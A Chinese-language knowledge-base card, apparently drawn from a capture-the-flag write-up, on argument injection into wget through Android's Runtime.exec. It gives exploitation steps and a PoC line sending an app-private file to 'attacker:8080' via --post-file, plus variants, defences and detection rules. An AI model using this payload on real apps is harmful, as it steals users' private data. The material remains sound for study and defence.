---
id: mobile-android-runtime-exec-wget-url-argument-injection-post-file-exfil
title: Android 应用 Runtime.exec 拼接 wget 与用户可控 URL：空格参数注入 --post-file 外带应用私有目录文件
type: scenario
domain: mobile
path: mobile/android
technique: android-wget-url-argument-injection-post-file-exfil
tags:
- android
- command-injection
- wget
- runtime-exec
- argument-injection
- file-exfil
- mobile
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1207
  verified_at: '2026-12-14T02:41:01+08:00'
  notes: 已对照原文正文核对：Runtime.exec拼接wget、--post-file外带、flag位于应用私有files目录的描述与原文一致；最终payload截图为外链未提供，卡内已声明为按正文还原；与web端wget换行注入卡触发条件不同，非重复
url: /docs/mobile/android/mobile-android-runtime-exec-wget-url-argument-injection-post-file-exfil/
draft: false
kb_aliases:
- wget --post-file 外带
- wget 参数注入
- Runtime.exec 参数注入
- Android 文件外带
- App 命令注入
---

## 一句话结论

Android 应用把用户可控字符串拼进 `wget` 命令并用 `Runtime.exec(String)` 执行时，即使没有 shell，`Runtime.exec` 也会按空白把字符串切成多个参数；攻击者在 URL 后追加 `--post-file=/data/data/<包名>/files/<文件>`，即可让 wget 把应用私有目录中的文件以 POST 请求体发送到攻击者服务器。

## 原理

- `Runtime.exec(String)` 内部按空白把整条命令切成 argv，不经过 shell；但它不会校验“用户可控段是否只能是一个参数”，因此输入中的空格与 `--` 选项会被当作新的命令行参数。
- wget 的 `--post-file=FILE` 会把 FILE 内容作为 POST 请求体发送到目标 URL；把 URL 指向攻击者服务器，即可把本地文件外带。
- 应用私有目录 `/data/data/<包名>/files/` 对应用自身可读；wget 以应用 uid 运行，能直接读取该文件。原文先试 `--post-file flag`（相对路径）失败，因为工作目录不是 files 目录；改用绝对路径后成功。
- 该场景与 shell 注入的区别：没有 shell 元字符解析，但“按空白分词 + 追加选项”足以完成参数注入；若应用改用 `ProcessBuilder` 固定参数数组且逐个校验，则注入不成立。

## 触发条件

- App 调用 `wget`，命令字符串包含用户可控部分（URL、查询参数、来自服务端 JSON 的字段等）。
- 使用 `Runtime.exec(String)`（按空白切分）或 shell 拼接执行；wget 存在于运行环境（系统自带、busybox/toybox 或 App 附带）。
- 目标文件位于应用可读路径（私有目录、SD 卡等），且设备可出网到攻击者服务器。
- 攻击者能触发该命令执行点（如提交接口参数、伪造服务端响应）。

## 利用步骤

1. 逆向/抓包确认 App 执行 `wget <用户输入>` 的拼接方式与输入来源。
2. 在攻击机启动可记录请求体的 HTTP 服务（如 nc 或简易 HTTP 服务器）。
3. 构造输入：`http://attacker:port/ --post-file=/data/data/<包名>/files/<目标文件>`；按实际拼接位置调整 URL 与选项顺序（必要时用 `--post-file` 的 `=` 形式避免额外空格限制）。
4. 触发 App 执行；攻击机收到 POST 请求，请求体即目标文件内容。
5. 路径未知时，结合包名与 Android 目录约定（`files/`、`shared_prefs/`、`databases/`、缓存目录）或错误信息探测。

## PoC

```text
# App 内部命令形态（示意）：
wget <用户输入>

# 注入后的 argv：
wget http://attacker:8080/ --post-file=/data/data/com.example.app/files/flag

# 攻击机侧收到：
POST / HTTP/1.1
Content-Length: <文件长度>

<文件内容>
```

说明：原文最终 payload 以截图给出、未在正文复述；此处按正文描述（`wget ... --post-file ...`、flag 位于 `/data/data/com.xuanxuan.getflag/files/`）还原最小形态，类名与路径按实际目标替换。

## 变体与关联

- 变体：wget 其他选项也可被注入，如 `-O` 覆盖写入文件、`--header` 自定义请求头、`--body-data` 发送数据；结合 `--post-file` 与 `--method=POST` 可控制外带方式。
- 变体：若为 shell 拼接执行，还可使用 `;`、`|`、反引号等直接命令注入，危害更大。
- 关联：[[web-generic-ssrf-wget-shorthand-ftp-decimal-ip-secret-path-exfil]] 是 wget 自身 URL 简写解析缺陷导致的外带，本卡是应用层把用户输入拼进 wget 命令导致的参数注入，触发点不同。
- 边界：`ProcessBuilder` 固定参数、对 URL 做严格校验（协议/域名/字符）、wget 不可用或应用无网络权限时不成立。

## 检测与防御

- 防御：不要把用户输入拼进命令行；使用 `ProcessBuilder` 传入固定参数数组，并对 URL 做白名单校验。
- 加固：移除/限制 wget 调用，改用应用内 HTTP 客户端；私有目录敏感文件加密，减少可外带价值。
- 检测：设备侧监控应用进程拉起 wget 且参数含 `--post-file`、`--body-data`、外部地址；网络侧检测应用发往陌生域名的 POST 请求与大体积请求体。
